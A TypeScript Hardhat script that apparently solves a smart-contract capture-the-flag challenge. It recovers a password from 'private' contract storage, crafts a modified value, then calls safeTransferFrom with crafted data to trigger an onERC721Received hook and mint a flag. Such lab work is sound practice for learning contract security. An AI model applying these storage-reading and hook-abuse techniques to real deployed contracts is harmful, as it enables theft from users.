import { HardhatRuntimeEnvironment } from "hardhat/types";
import { DeployFunction } from "hardhat-deploy/types";
import { Contract, ethers } from "ethers";

const solveChallenge10: DeployFunction = async function (hre: HardhatRuntimeEnvironment) {
  const { deployer } = await hre.getNamedAccounts();
  const signer = await hre.ethers.getSigner(deployer);

  console.log("🏁 Solving Challenge 10...");

  const nftFlags: Contract = await hre.ethers.getContract("NFTFlags", signer);
  const nftFlagsAddress = await nftFlags.getAddress();

  // === KIỂM TRA VÀ GIẢI CÁC CHALLENGE TIÊN QUYẾT ===
  console.log("1. Checking and solving prerequisites (Challenge 1 and 9)...");

  // Kiểm tra Challenge 1
  const hasMinted1 = await nftFlags.hasMinted(deployer, 1);
  if (!hasMinted1) {
    console.log("   -> Challenge 1 not solved. Solving now...");
    const challenge1: Contract = await hre.ethers.getContract("Challenge1", signer);
    await (await challenge1.registerMe("Solver for #10")).wait();
    console.log("   -> Challenge 1 solved.");
  } else {
    console.log("   -> Challenge 1 already solved.");
  }

  // Kiểm tra Challenge 9
  const hasMinted9 = await nftFlags.hasMinted(deployer, 9);
  if (!hasMinted9) {
    console.log("   -> Challenge 9 not solved. Solving now...");
    const challenge9: Contract = await hre.ethers.getContract("Challenge9", signer);
    const originalPassword = await hre.ethers.provider.getStorage(await challenge9.getAddress(), 1);
    const countHex = await hre.ethers.provider.getStorage(await challenge9.getAddress(), 2);
    const count = BigInt(countHex);
    const byteIndexToZero = Number(count % 32n);
    const passwordBytes = ethers.getBytes(originalPassword);
    passwordBytes[byteIndexToZero] = 0;
    const craftedPassword = ethers.hexlify(passwordBytes);
    await (await challenge9.mintFlag(craftedPassword)).wait();
    console.log("   -> Challenge 9 solved.");
  } else {
    console.log("   -> Challenge 9 already solved.");
  }

  // === TÌM TOKEN ID TỪ EVENT LOGS ===
  console.log("\n2. Finding the required token IDs from event logs...");

  const filter1 = nftFlags.filters.FlagMinted(deployer, null, 1);
  // `queryFilter` với blockTag 'latest' có thể không tìm thấy event trong cùng block,
  // nên chúng ta sẽ tìm từ block 0 để đảm bảo.
  const events1 = await nftFlags.queryFilter(filter1, 0, "latest");
  const lastEvent1 = events1[events1.length - 1];
  // Kiểm tra xem event có tồn tại và có thuộc tính 'args' không
  if (!lastEvent1 || !("args" in lastEvent1)) {
    throw new Error("Could not find a valid FlagMinted event for Challenge 1");
  }
  // Bây giờ TypeScript mới tin rằng lastEvent1 có 'args'
  const challenge1TokenId = lastEvent1.args.tokenId;

  const filter9 = nftFlags.filters.FlagMinted(deployer, null, 9);
  const events9 = await nftFlags.queryFilter(filter9, 0, "latest");
  const lastEvent9 = events9[events9.length - 1];
  // Kiểm tra xem event có tồn tại và có thuộc tính 'args' không
  if (!lastEvent9 || !("args" in lastEvent9)) {
    throw new Error("Could not find a valid FlagMinted event for Challenge 9");
  }
  // Bây giờ TypeScript mới tin rằng lastEvent9 có 'args'
  const challenge9TokenId = lastEvent9.args.tokenId;

  console.log(`   -> Found Token ID for Challenge 1: ${challenge1TokenId}`);
  console.log(`   -> Found Token ID for Challenge 9: ${challenge9TokenId}`);

  // === CHẾ TẠO THAM SỐ VÀ TẤN CÔNG ===
  console.log("\n3. Crafting parameters and triggering the onERC721Received hook...");

  const data = ethers.AbiCoder.defaultAbiCoder().encode(["uint256"], [challenge9TokenId]);

  const tx = await nftFlags["safeTransferFrom(address,address,uint256,bytes)"](
    deployer,
    nftFlagsAddress,
    challenge1TokenId,
    data,
  );
  await tx.wait();

  console.log("\n🎉 Challenge 10 solved successfully!");
};

export default solveChallenge10;
solveChallenge10.tags = ["solution10"];
